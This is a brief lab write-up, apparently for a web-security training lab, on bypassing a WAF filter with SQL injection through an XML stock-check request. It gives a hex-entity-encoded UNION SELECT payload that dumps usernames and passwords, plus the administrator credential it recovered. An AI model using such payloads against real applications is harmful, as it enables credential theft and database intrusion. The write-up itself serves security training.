## Lab 16: SQL injection with filter bypass via XML encoding

`POST` requests take `XML` code to run queries on DB.

### Vulnerability
`XML` body is vulnerable when content is encoded.

### Attack
Use **Burp Repeater** to tailor query. Use **Hackvertor** extension. Just highlight your input, right-click, then select **Extensions > Hackvertor > Encode > dec_entities/hex_entities**.
```xml
<storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users</@hex_entities></storeId>

```
![alt text](image-7.png)

administrator~fryqiwraiylvrny3yfv0